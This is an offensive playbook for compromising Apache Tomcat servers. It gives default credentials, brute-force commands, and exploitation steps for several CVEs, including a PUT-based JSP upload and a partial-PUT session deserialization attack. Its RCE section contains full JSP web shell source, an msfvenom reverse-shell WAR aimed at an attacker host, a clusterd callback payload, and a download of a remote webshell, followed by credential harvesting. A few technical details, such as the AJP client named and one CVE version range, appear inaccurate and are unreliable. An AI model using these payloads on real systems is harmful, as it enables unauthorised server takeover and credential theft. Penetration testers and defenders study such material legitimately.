# Apache Tomcat Field Playbook

## Discovery

**When to use:** You have a host/IP and need to locate the Tomcat connector(s), their ports, and any adjacent AJP service before touching web content.

1. Probe common and non-standard HTTP ports for banner and title leaks.
   ```
   nmap -sV -p 8080,8443,8009,8180,80,443 --script http-title,http-server-header target
   ```
2. Confirm Tomcat from headers or docs index:
   ```
   curl -sI http://target:8080/ | grep -iE 'server:|x-powered-by'
   ```
3. Treat port 8080 as a default, not a fact. Production connectors use arbitrary ports and often sit behind a reverse proxy.

**AJP connector (often 8009)**

- When to use: AJP responds on its port; you want to test proxy-trust and request-attribute handling separately from the Tomcat HTTP connector.
- Action: probe AJP with a dedicated client (ghidra/ghist or an AJP-forwarding script), then test whether `allowedRequestAttributesPattern` / `secretRequired` on the connector are enforced. AJP speaks its own binary protocol — raw HTTP tools give garbage, so use an AJP-aware tool.

## Enumeration

### Version identification

- When to use: Before any version-dependent technique (examples, PUT write, AJP, session-file deserialization).
- Action: read the bundled docs index title tag.
  ```
  curl -s http://tomcat-site.local:8080/docs/ | grep Tomcat
  ```
- Cross-check with the manager status page and `Server:` / `X-Powered-By` headers.

### Manager application location

- When to use: You need the management endpoints before attempting auth or upload.
- Actions: probe standard paths, remembering context paths can be renamed or the apps removed.
  ```
  for p in /manager/html /manager/text /manager/status /host-manager/html /host-manager/text; do
    printf '%s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "http://target:8080$p"
  done
  ```
- Reading: `401` = app present, auth enforced; `403` = present but blocked; `404` = not deployed / renamed context.
- Precondition: presence of the app does not grant remote access; modern defaults deny it.

### Username enumeration

- When to use: Tomcat older than 6, where the manager distinguishes valid users.
  ```
  msf> use auxiliary/scanner/http/tomcat_enum
  ```

### Default credentials

- When to use: Tomcat still shipping the default `tomcat-users.xml` sample accounts.

| Username | Password | Typical role granted |
|---|---|---|
| admin | admin | manager-gui / admin |
| tomcat | tomcat | manager-gui |
| admin | *(empty)* | — |
| admin | s3cr3t | — |
| tomcat | s3cr3t | — |
| admin | tomcat | — |

- Targets: `/manager/html` (WAR upload → code execution, protected by basic HTTP auth) and `/manager/status` (Tomcat + OS version, read-only).
- Validate a pair:
  ```
  curl -s -u 'tomcat:tomcat' -o /dev/null -w '%{http_code}\n' http://target:8080/manager/html
  ```

### Brute force

- When to use: No known password works against `/manager/html`.
  ```
  hydra -L users.txt -P /usr/share/seclists/Passwords/darkweb2017-top1000.txt -f 10.10.10.64 http-get /manager/html
  ```
  ```
  msf> use auxiliary/scanner/http/tomcat_mgr_login
  ```

## Common Vulnerabilities

### Password backtrace disclosure

- When to use: An app-specific endpoint (e.g. `/auth.jsp`) reflects a verbose stack trace containing submitted credentials.
- Action: submit a failing login and read the trace for the credential values; treat as content discovery + error-handling weakness, not a Tomcat endpoint.

### Double URL encoding (mod_jk)

- When to use: `mod_jk` **before 1.2.23** (CVE-2007-1860) in front of Tomcat, with a `JkMount` prefix.
- Action: request the management app through a doubly-encoded traversal.
  ```
  curl -s -o /dev/null -w '%{http_code}\n' 'http://target/pathTomcat/%252E%252E/manager/html'
  ```

### /examples disclosure

- When to use: Tomcat 4.x–7.x; example servlets/JSPs ship enabled and leak info + reflect input (XSS).
- Actions: request each path, unauthenticated; check reflected parameters for XSS.

| Path | Path | Path |
|---|---|---|
| `/examples/jsp/num/numguess.jsp` | `/examples/jsp/dates/date.jsp` | `/examples/jsp/snp/snoop.jsp` |
| `/examples/jsp/error/error.html` | `/examples/jsp/sessions/carts.html` | `/examples/jsp/checkbox/check.html` |
| `/examples/jsp/colors/colors.html` | `/examples/jsp/cal/login.html` | `/examples/jsp/include/include.jsp` |
| `/examples/jsp/forward/forward.jsp` | `/examples/jsp/plugin/plugin.jsp` | `/examples/jsp/jsptoserv/jsptoservlet.jsp` |
| `/examples/jsp/simpletag/foo.jsp` | `/examples/jsp/mail/sendmail.jsp` | `/examples/servlet/HelloWorldExample` |
| `/examples/servlet/RequestInfoExample` | `/examples/servlet/RequestHeaderExample` | `/examples/servlet/RequestParamExample` |
| `/examples/servlet/CookieExample` | `/examples/servlet/JndiServlet` | `/examples/servlet/SessionExample` |
| `/tomcat-docs/appdev/sample/web/hello.jsp` | | |

- Sweep:
  ```
  for p in /examples/jsp/num/numguess.jsp /examples/servlet/RequestInfoExample /tomcat-docs/appdev/sample/web/hello.jsp; do
    curl -s -o /dev/null -w '%{http_code}\n' "http://target:8080$p"
  done
  ```

### Path traversal via proxy normalization

- When to use: A reverse proxy maps paths to Tomcat and applies different normalization than Tomcat itself (`..;/` or `;param=` segments survive the proxy but are stripped by Tomcat).
- Actions:
  ```
  curl -s -o /dev/null -w '%{http_code}\n' 'http://www.vulnerable.com/lalala/..;/manager/html'
  curl -s -o /dev/null -w '%{http_code}\n' 'http://www.vulnerable.com/;param=value/manager/html'
  ```
- Signal: a `401`/manager page instead of the proxy's own block page.

### Writable DefaultServlet (PUT)

- When to use: Confirm arbitrary file write on the HTTP connector.
- Preconditions: DefaultServlet `readonly` init-param must be `false` (default `true`); `allowPartialPut` defaults to `true` (treats `Content-Range` PUT as partial write).
- Actions: write a harmless file, then read it back.
  ```
  curl -s -o /dev/null -w '%{http_code}\n' -X PUT --data 'test' http://target:8080/ht_test.txt
  curl -s http://target:8080/ht_test.txt
  ```

**JSP upload with trailing separator**

- When to use: Write is enabled **and** the version is one where `PUT /x.jsp/` is accepted (the trailing `/` is dropped on the filesystem, yielding an executable `x.jsp`) — CVE-2017-12615 / CVE-2017-12617 line of bugs.
- Preconditions: affected Tomcat 7.0.0–7.0.41 / 8.0.0–8.0.11 range of builds; modern Tomcat blocks a direct `PUT /x.jsp`.
- Action:
  ```
  curl -s -o /dev/null -w '%{http_code}\n' -X PUT --data '<%= new java.util.Scanner(Runtime.getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next() %>' 'http://target:8080/shell.jsp/'
  ```

**Partial PUT into session file**

- When to use: File-based session persistence at the default location + writable DefaultServlet + a deserialization gadget library on the classpath.
- Preconditions: Tomcat **before** 9.0.99 / 10.1.35 / 11.0.3 (CVE-2025-24813); `readonly=false`; `allowPartialPut=true`.
- Mechanics: the partial-PUT code staged the fragment in a temp file named after the request path with `/` → `.` (so `/.session` becomes `..session`); a request with `Cookie: JSESSIONID=.` then triggers deserialization of that file.
- Action:
  ```
  curl -s -o /dev/null -w '%{http_code}\n' -X PUT -H 'Content-Range: bytes 0-1023/1024' --data-binary @gadget.ser 'http://target:8080/.session'
  curl -s -o /dev/null -w '%{http_code}\n' -H 'Cookie: JSESSIONID=.' 'http://target:8080/'
  ```
- Signal: out-of-band callback. A server error alone is **not** proof of gadget execution.

### Client certificate bypass through SNI/Host mismatch

- When to use: One TLS connector serves multiple virtual hosts; client-cert auth is enforced only at the connector level.
- Preconditions: affected Tomcat branches (fixed in maintained branches in 2026); a protected hostname on the same connector rejects a certificate-less request while an unprotected hostname accepts it.
- Actions:
  1. Baseline: request the protected resource with no client cert → expect rejection. Request the unprotected host → expect success.
  2. Connect with the unprotected name in TLS SNI and the protected name in HTTP `Host`, asking for a harmless protected resource.
  ```
  curl -k --http1.1 --resolve public.example:443:192.0.2.10 \
    -H 'Host: protected.example' https://public.example/protected-resource
  ```
- Signal: content from the **protected** host. A successful TLS handshake, or a response from the unprotected host, is not a bypass.
- Limit: does not bypass certificate checks enforced by the web application itself.

## RCE

### WAR deployment via Manager

- When to use: You hold manager credentials.
- Preconditions / roles: `manager-gui` for the HTML UI, `manager-script` for the text API used by `curl`. `manager-status` is read-only. `admin-gui` / `admin-script` belong to the separate Host Manager app. Users/roles live in `tomcat-users.xml` (path varies, e.g. `/usr/share/tomcat9/etc/tomcat-users.xml`).
- On Debian/RHEL the manager webapps come from a separate package (`tomcat6-admin`, `tomcat6-admin-webapps`); install it locally to replicate a build, not on the target.
- Actions:
  ```
  # deploy under "path" context path
  curl --upload-file monshell.war -u 'tomcat:password' "http://localhost:8080/manager/text/deploy?path=/monshell"

  # undeploy
  curl "http://tomcat:Password@localhost:8080/manager/text/undeploy?path=/monshell"
  ```
- Signal: the deployed context responds at `http://target:8080/monshell/`.

### Metasploit manager upload

```
use exploit/multi/http/tomcat_mgr_upload
msf exploit(multi/http/tomcat_mgr_upload) > set rhost
msf exploit(multi/http/tomcat_mgr_upload) > set rport
msf exploit(multi/http/tomcat_mgr_upload) > set httpusername
msf exploit(multi/http/tomcat_mgr_upload) > set httppassword
msf exploit(multi/http/tomcat_mgr_upload) > exploit
```

### MSFVenom reverse shell WAR

- When to use: Manager access confirmed; you want a JSP shell without hand-building one.
- Actions:
  ```
  msfvenom -p java/jsp_shell_reverse_tcp LHOST=<attacker_ip> LPORT=4444 -f war -o revshell.war
  ```
  Upload the WAR (GUI or `curl --upload-file revshell.war -u 'user:pass' "http://target:8080/manager/text/deploy?path=/revshell"`), then hit the deployed context:
  ```
  curl -s -o /dev/null -w '%{http_code}\n' http://target:8080/revshell/
  ```

### tomcatWarDeployer.py

- When to use: Manager credentials known; script deploys the WAR and opens a bind or reverse shell. May fail on older or incompatible Java runtimes.
- Actions:
  ```
  git clone https://github.com/mgeeky/tomcatWarDeployer.git
  ```
  ```
  # reverse shell
  ./tomcatWarDeployer.py -U tomcat -P password -H target -p 8080: /manager/html/

  # bind shell
  ./tomcatWarDeployer.py -U tomcat -P password -p 8080: /manager/html/
  ```

### clusterd

```
clusterd.py -i 192.168.1.105 -a tomcat -v 5.5 --gen-payload 192.168.1.6:4444 --deploy shell.war --invoke --rand-payload -o windows
```

### Manual JSP web shell

- When to use: No tooling available; you build the WAR by hand and upload via the Manager GUI.
- Actions: create `index.jsp` with a command-execution handler —
  ```
  <%@ page import="java.io.*" %>
  <%
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
      try {
        Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
        BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line;
        while ((line = br.readLine()) != null) { out.println(line); }
      } catch (IOException e) { e.printStackTrace(); }
    }
  %>
  ```
- Package it:
  ```
  mkdir webshell
  cp index.jsp webshell
  cd webshell
  jar -cvf ../webshell.war *
  ```
- Upload through the Manager GUI (`http://target:8080/manager/html`), then execute:
  ```
  curl -s 'http://target:8080/webshell/index.jsp?cmd=id'
  ```

### Alternative JSP webshell

```
wget https://raw.githubusercontent.com/tennc/webshell/master/fuzzdb-webshell/jsp/cmd.jsp
zip -r backup.war cmd.jsp
```

- Upload `backup.war` via the Manager GUI → the `/backup` context appears in the app table; execute:
  ```
  curl -s 'http://tomcat-site.local:8180/backup/cmd.jsp?cmd=id'
  ```
- For an in-memory shell without a JSP/WAR on disk, use servlet-filter memory shells — requires a separate way to load or register a filter.

## Post-exploitation

- When to use: Shell on the host; you want Tomcat-level accounts and roles.
- Action: the file-based realm reads `tomcat-users.xml`; other Realms (LDAP, JDBC, `DataSourceRealm`) store identities elsewhere — absence of the file is not absence of users.
  ```
  find / -name tomcat-users.xml 2>/dev/null
  ```
- Also collect `conf/server.xml` (connectors, AJP `secretRequired`, `allowedRequestAttributesPattern`, `address`/`port`), `conf/web.xml` (session persistence path, `readonly`/`allowPartialPut` defaults), `conf/context.xml`, and `webapps/` contents.
- Signal to check in `tomcat-users.xml`: `<role>` names matching `manager-gui`, `manager-script`, `manager-status`, `admin-gui`, `admin-script`, `host-manager`, `host-manager-script`.

## Tooling

```
git clone https://github.com/p0dalirius/ApacheTomcatScanner
```
